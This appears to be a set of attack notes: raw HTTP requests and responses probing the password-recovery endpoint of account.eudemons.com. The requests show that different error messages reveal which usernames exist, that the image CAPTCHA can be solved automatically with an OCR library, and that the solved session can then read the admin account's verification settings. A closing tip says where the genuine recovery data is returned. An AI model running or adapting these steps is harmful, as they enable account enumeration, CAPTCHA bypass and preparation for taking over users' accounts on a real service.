--- 实测请求 1：admin 存在 ---
POST /v3/Handler/Default.ashx HTTP/1.1
Host: account.eudemons.com
Referer: https://account.eudemons.com/v3/GetPasswordDirectlyV2.htm
Content-Type: application/x-www-form-urlencoded

Action=directlyselectcheckwayV2&Business=passwordsafe&username=admin&validater=zzzz&Rnd=0.6611&EncryptionVersion=1742801402
=> 200 / 361B {"Code":20401,"Message":"The Validation Code entered is incorrect, please enter again."}

--- 实测请求 2：不存在账号 ---
Action=directlyselectcheckwayV2&Business=passwordsafe&username=99&validater=zzzz&Rnd=0.6611&EncryptionVersion=1742801402
=> 200 / 319B {"Code":20401,"Message":"Invalid Account ID!"}

--- 实测请求 3：过码（ddddocr => kmxm）---
GET /vcode.gif.ashx?pid=VerifyCode_Business_GetPassword&TextCount=4
=> 200 image/x-png 10402B + Set-Cookie ASP.NET_SessionId
POST 同会话 username=admin&validater=kmxm
=> 200 / 300B {"Code":20602}

--- 实测请求 4：同会话读 admin 身份配置 ---
Action=IdentityAuthenticationOption&Business=IdentityAuthentication&operation=9&username=admin&EncryptionVersion=1742801402
=> 200 / 222B {"CooperatorID":100,"IdentityItems":4,"SecurityCodeTitle":"Security Code","IsIdCard":true,"PwdMobile":"","IsNeedEmailCode":true,"IsPwdEmailEnable":true,"Code":20602}

--- 注意 ---
免码阶段（20401）响应里的 IsPwdMobileEnable / PwdMobileFormat 为默认值（本轮 5 个已存在账号全 false/null），不要当作真实绑定信息；真实配置需过码后取。